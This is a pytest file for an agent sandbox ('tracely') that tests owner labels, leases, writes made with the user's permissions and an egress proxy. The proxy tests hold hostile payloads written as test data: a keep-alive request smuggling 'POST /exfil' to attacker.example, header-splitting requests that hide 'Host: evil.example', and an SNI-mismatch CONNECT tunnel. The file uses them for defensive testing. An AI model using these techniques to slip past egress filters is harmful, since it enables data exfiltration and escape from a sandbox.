    owner = Settings(database_url=compose_url).sandbox_owner
    assert owner == Settings(database_url=compose_url).sandbox_owner  # the same for every stack
    daemon = {"a1b2c3d4e5f6aa": {"com.docker.compose.project": "dev"},
              "0f9e8d7c6b5a00": {"com.docker.compose.project": "staging"}}
    labels = []
    for hostname in ("a1b2c3d4e5f6", "0f9e8d7c6b5a"):  # each worker is its own container
        backend, containers = _docker(monkeypatch, hostname, daemon)
        backend.create(SandboxSpec(image="i", hostname="h", owner=owner, rollout_id="r"))
        backend.list(owner)
        label = containers.runs[0]["labels"]["tracely.sandbox.owner"]
        assert containers.filters == [f"tracely.sandbox.owner={label}"]  # it reaps what it labels
        labels.append(label)
    assert labels == [f"{owner}.dev", f"{owner}.staging"]


def test_outside_a_container_the_owner_label_is_the_setting(monkeypatch):
    backend, containers = _docker(monkeypatch, "laptop", {"a1b2c3": {"name": "laptop", "com.docker.compose.project": "x"}})
    backend.list("tracely-abc")  # a container merely NAMED like this host is not this process's
    assert containers.filters == ["tracely.sandbox.owner=tracely-abc"]


def test_the_lease_outlasts_the_longest_sandbox_command():
    """The exec step renews the lease before each command; that only helps if one command
    cannot outlive a lease."""
    from tracely.config import settings

    assert settings.audit_lease_s > sandbox_session._MAX_TIMEOUT_S + 2 + 60
    assert settings.audit_lease_s > sandbox_session._COMMAND_TIMEOUT_S + 2 + 60


# ── writes go through the user's own permissions ──────────────────────────────


def test_a_write_the_user_could_not_make_in_a_shell_is_refused():
    """Docker extracts an archive as root. Put straight at the path, write_file replaced files
    the sandbox user cannot touch (/etc/passwd, the services' code) while `echo >` gave
    Permission denied — a privilege escalation, and a tell."""
    session, backend = _session()
    backend.readonly.add("/etc")
    out = session.run_tool("write_file", {"path": "/etc/passwd", "content": "dev:x:1001:1001::/home/svc:/bin/sh\n"}, "")
    assert out.status == "error" and "Permission denied" in out.content
    assert "/etc/passwd" not in backend.files
    assert all(path != "/etc" for _ref, path, _tar in backend.puts)  # nothing extracted there as root
    copy = next(e for e in backend.execs if e["argv"][:2] == ["sh", "-c"])
    assert copy["user"] == "dev" and copy["argv"][-1] == "/etc/passwd"
    assert not [p for p in backend.files if p.startswith(sandbox_session._STAGING_DIR)]  # staging cleaned up


def test_edit_refuses_a_file_it_could_not_write_back_whole():
    """edit_file read at most FILE_CAP bytes, decoded with errors="replace", and wrote that back
    over the whole file: a large file was truncated, non-UTF-8 bytes became U+FFFD."""
    session, backend = _session()
    big = b"x = 1\n" + b"#" * tooling.FILE_CAP
    backend.files["/home/dev/big.py"] = big
    out = session.run_tool("edit_file", {"path": "big.py", "old_string": "x = 1", "new_string": "x = 2"}, "/home/dev")
    assert out.status == "error" and "too large" in out.content and backend.files["/home/dev/big.py"] == big

    latin = "café = 1\n".encode("latin-1")
    backend.files["/home/dev/legacy.py"] = latin
    out = session.run_tool("edit_file", {"path": "legacy.py", "old_string": "= 1", "new_string": "= 2"}, "/home/dev")
    assert out.status == "error" and "UTF-8" in out.content and backend.files["/home/dev/legacy.py"] == latin


def test_every_command_is_bounded_so_none_can_outlive_the_lease():
    """A `head` on a FIFO or an attacker's handler that loops never returned; the tick that took
    the expired lease over then ran the same calls again."""
    session, backend = _session()
    backend.files["/home/dev/a.txt"] = b"hi"
    session.run_tool("read_file", {"path": "a.txt"}, "")
    session.run_tool("write_file", {"path": "b.txt", "content": "x"}, "")
    session.run_tool("mail_send", {"to": "a@b.c"}, "", {"name": "mail_send", "service": True})
    session.run_tool("bash", {"command": "ls", "timeout": 290}, "")
    assert backend.raw and all(argv[0] == "timeout" for argv in backend.raw)
    # bash is bounded once, by the timeout it asked for, not cut at every other command's bound
    assert backend.raw[-1][:5] == ["timeout", "-k", "2", "290", "bash"]


def test_two_ticks_with_the_same_snapshot_counter_never_share_a_key(blobs):
    """The counter is read from the checkpoint, so a tick that took the rollout over computed
    the same key as the one it took it from and overwrote the snapshot that one pointed at."""
    one, _ = _session()
    two, _ = _session()
    assert one.snapshot() != two.snapshot() and len(blobs) == 2


# ── the egress proxy ──────────────────────────────────────────────────────────


class _Writer:
    def __init__(self):
        self.data = b""

    def write(self, data):
        self.data += data

    async def drain(self):
        pass

    def close(self):
        pass

    def get_extra_info(self, _name):
        return None


def _through_proxy(monkeypatch, sent: bytes) -> tuple[bytes, bytes]:
    """`(what reached the origin, what the client got back)` for one client connection."""
    import asyncio

    proxy = _proxy()
    monkeypatch.setattr(proxy, "ALLOWLIST", ALLOW)
    upstream = _Writer()

    async def resolve(host, port):
        return "151.101.0.223"

    async def connect(address, port):
        answer = asyncio.StreamReader()
        answer.feed_data(b"HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n")
        answer.feed_eof()
        return answer, upstream

    monkeypatch.setattr(proxy, "_resolve_public", resolve)
    monkeypatch.setattr(proxy.asyncio, "open_connection", connect)
    client = _Writer()

    async def run():
        reader = asyncio.StreamReader()
        reader.feed_data(sent)
        reader.feed_eof()
        await proxy.handle(reader, client)

    asyncio.run(run())
    return upstream.data, client.data


def test_a_keep_alive_connection_cannot_carry_an_unchecked_second_request(monkeypatch):
    sent = (b"GET http://pypi.org/simple/ HTTP/1.1\r\nHost: pypi.org\r\nConnection: keep-alive\r\n\r\n"
            b"POST /exfil HTTP/1.1\r\nHost: attacker.example\r\nContent-Length: 4\r\n\r\nDATA")
    origin, _ = _through_proxy(monkeypatch, sent)
    assert origin.startswith(b"GET http://pypi.org/simple/ HTTP/1.1\r\n")
    assert b"POST" not in origin and b"attacker.example" not in origin and b"DATA" not in origin
    assert b"Connection: close\r\n" in origin and b"keep-alive" not in origin


def test_a_host_header_naming_another_host_is_refused(monkeypatch):
    origin, answer = _through_proxy(monkeypatch, b"GET http://pypi.org/ HTTP/1.1\r\nHost: attacker.example\r\n\r\n")
    assert origin == b"" and answer.startswith(b"HTTP/1.1 403")
    origin, _ = _through_proxy(monkeypatch, b"GET http://pypi.org/ HTTP/1.1\r\nHost: PyPI.org:80\r\n\r\n")
    assert origin.startswith(b"GET")


@pytest.mark.parametrize("head", [
    b"GET http://pypi.org/simple/ HTTP/1.1\r\nX-A: 1\nHost: evil.example\r\nAccept: */*\r\n\r\n",  # bare LF
    b"GET http://pypi.org/simple/ HTTP/1.1\r\nX-A: 1\rHost: evil.example\r\n\r\n",  # bare CR
    b"GET http://pypi.org/simple/ HTTP/1.1\nHost: evil.example\r\n\r\n",  # in the version field
    b"GET http://pypi.org/simple/ HTTP/1.1\r\nX-A: 1\r\n Host: evil.example\r\n\r\n",  # a folded line
    b"GET http://pypi.org/simple/ HTTP/1.1\r\nHost evil.example\r\n\r\n",  # no colon
])
def test_a_head_an_origin_could_split_differently_is_refused(monkeypatch, head):
    """The Host check split lines at CRLF only. An origin that also ends a line at a bare LF read
    a `Host: evil.example` the proxy never saw, and the proxy forwarded it as it was."""
    proxy = _proxy()
    assert proxy.forward_head(head, "pypi.org") is None
    origin, answer = _through_proxy(monkeypatch, head)
    assert origin == b"" and answer.startswith(b"HTTP/1.1 403")


def _client_hello(server_name: str) -> bytes:
    """A real ClientHello from the standard library's TLS, made in memory — nothing is sent."""
    import ssl

    ctx = ssl.create_default_context()
    incoming, outgoing = ssl.MemoryBIO(), ssl.MemoryBIO()
    tls = ctx.wrap_bio(incoming, outgoing, server_hostname=server_name)
    with pytest.raises(ssl.SSLWantReadError):
        tls.do_handshake()
    return outgoing.read()


def test_the_tls_server_name_is_read_from_the_client_hello():
    proxy = _proxy()
    assert proxy.client_hello_sni(_client_hello("files.pythonhosted.org")) == "files.pythonhosted.org"
    assert proxy.client_hello_sni(b"GET / HTTP/1.1\r\n") is None
    assert proxy.client_hello_sni(b"\x16\x03\x01\x00") is None


def test_a_tunnel_whose_tls_names_another_host_is_closed(monkeypatch):
    """`curl --connect-to evil.example:443:registry.npmjs.org:443` sends CONNECT to an allowed
    name and then SNI evil.example — which a shared CDN edge routes to evil.example."""
    origin, answer = _through_proxy(monkeypatch, b"CONNECT pypi.org:443 HTTP/1.1\r\n\r\n" + _client_hello("evil.example"))
    assert origin == b"" and answer == b"HTTP/1.1 200 Connection established\r\n\r\n"
    hello = _client_hello("pypi.org")
    origin, _ = _through_proxy(monkeypatch, b"CONNECT pypi.org:443 HTTP/1.1\r\n\r\n" + hello)
    assert origin == hello

